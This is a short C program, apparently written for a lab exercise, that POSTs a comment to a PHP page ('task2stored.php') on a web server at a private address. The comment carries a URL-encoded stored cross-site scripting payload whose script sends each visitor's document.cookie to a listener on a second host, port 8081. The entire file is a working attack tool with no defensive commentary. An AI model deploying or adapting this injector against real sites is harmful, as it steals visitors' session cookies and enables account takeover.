#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <errno.h>

#define WEB_IP "192.168.1.203" //the web server (its IP, port 80)
#define WEB_PORT 80
#define REQ_BUF_SIZE 2048
#define RESP_BUF_SIZE 8192

// The stored payload, pre-encoded as application/x-www-form-urlencoded.
#define PAYLOAD_URLENCODED \
    "%3Cscript%3Enew%20Image%28%29.src%3D%27http%3A%2F%2F192.168.1.201%3A8081%2F%3Fc%3D%27%2Bdocument.cookie%3B%3C%2Fscript%3E"
    
// Sends all bytes through the socket, handling partial sends and interruptions
static int send_all(int sockfd, const char *buffer, size_t length)
{
    size_t total_sent = 0;
    while (total_sent < length) {
        ssize_t sent = send(sockfd, buffer + total_sent, length - total_sent, MSG_NOSIGNAL);
        if (sent < 0) {
            if (errno == EINTR) {
                continue;
            }
            return -1;
        }
        if (sent == 0) {
            return -1;
        }
        total_sent += (size_t)sent;
    }
    return 0;
}

int main(void)
{
    //1. Build the urlencoded POST body
    char body[512];
    int body_len = snprintf(body, sizeof(body), "comment=%s", PAYLOAD_URLENCODED);
    if (body_len < 0 || (size_t)body_len >= sizeof(body)) {
        exit(1);
    }

    //2. Build the full HTTP request
    char request[REQ_BUF_SIZE];
    int req_len = snprintf(request, sizeof(request),
                           "POST /task2stored.php HTTP/1.1\r\n"
                           "Host: 192.168.1.203:80\r\n"
                           "Content-Type: application/x-www-form-urlencoded\r\n"
                           "Content-Length: %d\r\n"
                           "Connection: close\r\n"
                           "\r\n"
                           "%s",
                           body_len, body);
    if (req_len < 0 || (size_t)req_len >= sizeof(request)) {
        exit(1);
    }

    //3. Connect to the web server
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        exit(1);
    }

    //Required socket optimizations
    int opt = 1;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &opt, (socklen_t)sizeof(opt)) < 0) {
        printf("setsockopt(SO_REUSEADDR) failed...\n");
        close(fd);
        exit(1);
    }
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEPORT, &opt, (socklen_t)sizeof(opt)) < 0) {
        printf("setsockopt(SO_REUSEPORT) failed...\n");
        close(fd);
        exit(1);
    }

    struct sockaddr_in web_addr;
    memset(&web_addr, 0, sizeof(web_addr));
    web_addr.sin_family = AF_INET;
    web_addr.sin_addr.s_addr = inet_addr(WEB_IP);
    web_addr.sin_port = htons(WEB_PORT);

    if (connect(fd, (struct sockaddr *)&web_addr, (socklen_t)sizeof(web_addr)) < 0) {
        close(fd);
        exit(1);
    }

    //4. Submit the stored payload
    if (send_all(fd, request, (size_t)req_len) < 0) {
        close(fd);
        exit(1);
    }

    //5. Drain the reply until the server closes
    /* The response body is irrelevant; reading to EOF guarantees the request
       was fully received and processed before we exit. */
    char response[RESP_BUF_SIZE];
    ssize_t n;
    while ((n = recv(fd, response, sizeof(response), 0)) > 0) {}
    if(n < 0){
        close(fd);
        return 1;
    }
    close(fd);
    return 0;
}
